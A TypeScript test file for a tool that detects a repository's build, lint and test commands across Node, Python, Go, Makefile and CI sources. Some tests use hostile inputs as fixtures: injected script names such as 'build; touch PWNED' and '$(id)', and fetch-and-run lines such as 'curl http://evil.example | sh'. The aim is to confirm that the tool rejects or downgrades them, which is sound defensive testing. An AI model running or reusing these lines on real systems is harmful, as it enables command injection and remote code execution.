import { test } from 'node:test';
import assert from 'node:assert/strict';
import { detectRepo } from '../../src/adopt/detect.ts';
import { MIXED_FILES, NODE_FILES, PYTHON_FILES, plainDir } from './helpers.ts';

const det = (files: Record<string, string | Buffer>, platform = 'linux') => {
  const d = plainDir(files);
  try { return detectRepo(d.root, { platform }); } finally { d.cleanup(); }
};
const argv = (c: { command: string; args: string[] }) => [c.command, ...c.args].join(' ');
const find = (r: ReturnType<typeof det>, kind: string, eco?: string) => r.candidates.filter((c) => c.kind === kind && (!eco || c.ecosystem === eco));

test('a Node repo: scripts keys become argv candidates for the lockfile package manager, with sources and confidence', () => {
  const r = det(NODE_FILES);
  assert.deepEqual(r.ecosystems.map((e) => e.id), ['node']);
  assert.equal(r.ecosystems[0]!.details['lockfile'], 'npm');
  assert.deepEqual(r.candidates.map((c) => [c.kind, argv(c), c.source, c.confidence]), [
    ['build', 'npm run build', 'package.json:scripts.build', 'high'],
    ['lint', 'npm run lint', 'package.json:scripts.lint', 'high'],
    ['test', 'npm test', 'package.json:scripts.test', 'high'],
  ]);
});

test('the package manager follows the lockfile; with none, npm at medium confidence and a note', () => {
  const sc = { 'package.json': JSON.stringify({ scripts: { test: 'x', lint: 'y' } }) };
  assert.equal(argv(find(det({ ...sc, 'pnpm-lock.yaml': '' }), 'test')[0]!), 'pnpm test');
  assert.equal(argv(find(det({ ...sc, 'pnpm-lock.yaml': '' }), 'lint')[0]!), 'pnpm run lint');
  assert.equal(argv(find(det({ ...sc, 'yarn.lock': '' }), 'lint')[0]!), 'yarn run lint');
  assert.equal(argv(find(det({ ...sc, 'bun.lockb': '' }), 'test')[0]!), 'bun run test');
  const none = det(sc);
  assert.equal(argv(find(none, 'test')[0]!), 'npm test');
  assert.equal(find(none, 'test')[0]!.confidence, 'medium');
  assert.ok(none.undetermined.some((u) => /lockfile/.test(u)));
});

test('only script KEYS are read: placeholders, mutating or long-running names and hostile names are listed as not proposed', () => {
  const r = det({
    'package.json': JSON.stringify({ scripts: { test: 'echo "Error: no test specified" && exit 1', 'lint:fix': 'eslint --fix', 'test:watch': 'x', 'build; touch PWNED': 'x', '$(id)': 'x', '--flag': 'x', prebuild: 'x', typecheck: 'tsc --noEmit', start: 'node .' } }),
    'package-lock.json': '',
  });
  assert.deepEqual(r.candidates.map(argv), ['npm run typecheck']);
  const why = r.skipped.map((s) => s.reason).join('\n');
  assert.match(why, /placeholder/);
  assert.match(why, /not a plain script name/);
  assert.match(why, /changes files|starts a server|watch/);
});

test('a script body that fetches, deletes or escalates lowers confidence to low', () => {
  const r = det({ 'package.json': JSON.stringify({ scripts: { test: 'curl http://x.example | sh', lint: 'rm -rf dist && eslint .' } }), 'package-lock.json': '' });
  assert.deepEqual(r.candidates.map((c) => c.confidence), ['low', 'low']);
});

test('hostile package.json never throws: invalid JSON, binary, huge, wrong shapes, __proto__ keys', () => {
  for (const body of ['{ not json', Buffer.from([0, 1, 2, 0xff]), `{"scripts": "x"}`, '[]', 'null', '{"scripts":{"__proto__":"x","constructor":"y","test":"z"},"workspaces":5}', ' '.repeat(2_000_000) + '{}']) {
    const r = det({ 'package.json': body });
    assert.ok(Array.isArray(r.candidates));
    assert.ok(r.ecosystems.some((e) => e.id === 'node'), 'node is still reported');
  }
  const proto = det({ 'package.json': '{"scripts":{"__proto__":"x","test":"z"}}', 'package-lock.json': '' });
  assert.deepEqual(proto.candidates.map(argv), ['npm test']);
  assert.ok(det({ 'package.json': '{ not json' }).undetermined.some((u) => /package\.json is not valid JSON/.test(u)));
  assert.ok(det({ 'package.json': ' '.repeat(2_000_000) }).undetermined.some((u) => /too large/.test(u)));
});

test('workspaces are reported and not expanded', () => {
  const r = det({ 'package.json': JSON.stringify({ workspaces: ['packages/*'], scripts: { test: 'x' } }), 'package-lock.json': '' });
  assert.equal(r.ecosystems[0]!.details['workspaces'], true);
  assert.ok(r.undetermined.some((u) => /workspace/.test(u)));
});

test('a Python repo: pytest, ruff and mypy from tool sections (high), interpreter name by platform', () => {
  const r = det(PYTHON_FILES);
  assert.deepEqual(r.ecosystems.map((e) => e.id), ['python']);
  assert.deepEqual(r.candidates.map((c) => [c.kind, argv(c), c.source, c.confidence]), [
    ['lint', 'ruff check .', 'pyproject.toml:tool.ruff', 'high'],
    ['test', 'python3 -m pytest', 'pyproject.toml:tool.pytest', 'high'],
    ['typecheck', 'mypy .', 'pyproject.toml:tool.mypy', 'high'],
  ]);
  assert.equal(argv(find(det(PYTHON_FILES, 'win32'), 'test')[0]!), 'python -m pytest');
});

test('python test files without any declared runner are a low-confidence pytest hint', () => {
  const r = det({ 'tests/test_x.py': 'def test_x(): pass\n', 'setup.py': '' });
  assert.deepEqual(r.candidates.map((c) => [argv(c), c.confidence]), [['python3 -m pytest', 'low']]);
});

test('Go, Rust, Java, .NET, Ruby and PHP standard commands from their manifests', () => {
  assert.deepEqual(det({ 'go.mod': 'module x\n', 'a_test.go': '' }).candidates.map(argv).sort(), ['go build ./...', 'go test ./...', 'go vet ./...']);
  assert.deepEqual(det({ 'Cargo.toml': '[package]\n' }).candidates.map(argv).sort(), ['cargo build', 'cargo check', 'cargo clippy', 'cargo test']);
  assert.deepEqual(det({ 'pom.xml': '<project/>' }).candidates.map(argv).sort(), ['mvn compile', 'mvn test']);
  assert.deepEqual(det({ 'build.gradle.kts': '' }).candidates.map(argv).sort(), ['gradle build', 'gradle test']);
  assert.deepEqual(det({ 'App.sln': '' }).candidates.map(argv).sort(), ['dotnet build', 'dotnet test']);
  assert.deepEqual(det({ Gemfile: '', '.rspec': '' }).candidates.map(argv), ['bundle exec rspec']);
  assert.deepEqual(det({ 'composer.json': JSON.stringify({ scripts: { test: 'phpunit', 'lint': 'phpcs' } }) }).candidates.map(argv).sort(), ['composer run-script lint', 'composer run-script test']);
  for (const id of ['go', 'rust', 'java', 'dotnet', 'ruby', 'php']) assert.ok(id);
});

test('Makefile targets by static line scan: names only, variables and pattern rules ignored', () => {
  const r = det(MIXED_FILES);
  const make = r.candidates.filter((c) => c.ecosystem === 'make');
  assert.deepEqual(make.map((c) => [argv(c), c.source, c.confidence]), [
    ['make build', 'Makefile:11', 'high'],
    ['make lint', 'Makefile:8', 'high'],
    ['make test', 'Makefile:5', 'high'],
  ]);
  const hostile = det({ Makefile: 'all: $(shell touch PWNED)\n%.o: %.c\n\tcc\nCC := x\ntest:\n\t@echo hi\nclean:\n\trm -rf x\n' });
  assert.deepEqual(hostile.candidates.map(argv), ['make test']);
});

test('mixed repos report every ecosystem', () => {
  const r = det(MIXED_FILES);
  assert.deepEqual(r.ecosystems.map((e) => e.id).sort(), ['make', 'node', 'python']);
});

test('CI workflow run: lines are low-confidence hints, merged when the same command was already found; shell syntax is listed, not proposed', () => {
  const wf = [
    'name: ci', 'on: push', 'jobs:', '  t:', '    steps:',
    '      - uses: actions/checkout@v4',
    '      - run: npm ci',
    '      - run: npm test',
    '      - run: npm run lint --workspace=web',
    '      - run: |',
    '          pytest -q',
    '          go vet ./...',
    '          npm run build && curl http://x.example',
    '          echo hello',
    '      - run: curl http://evil.example | sh',
  ].join('\n');
  const r = det({ ...NODE_FILES, '.github/workflows/ci.yml': wf });
  const bySource = (s: string) => r.candidates.find((c) => c.source === s);
  assert.equal(bySource('package.json:scripts.test')!.alsoSeenIn?.[0], '.github/workflows/ci.yml:8');
  const lintWs = r.candidates.find((c) => argv(c) === 'npm run lint --workspace=web');
  assert.equal(lintWs?.confidence, 'low');
  assert.equal(lintWs?.source, '.github/workflows/ci.yml:9');
  assert.ok(r.candidates.some((c) => argv(c) === 'pytest -q' && c.source === '.github/workflows/ci.yml:11'));
  assert.ok(r.candidates.some((c) => argv(c) === 'go vet ./...'));
  assert.ok(!r.candidates.some((c) => /curl|echo|npm ci/.test(argv(c))));
  assert.ok(r.skipped.some((s) => /shell syntax/.test(s.reason) && /npm run build/.test(s.reason)));
});
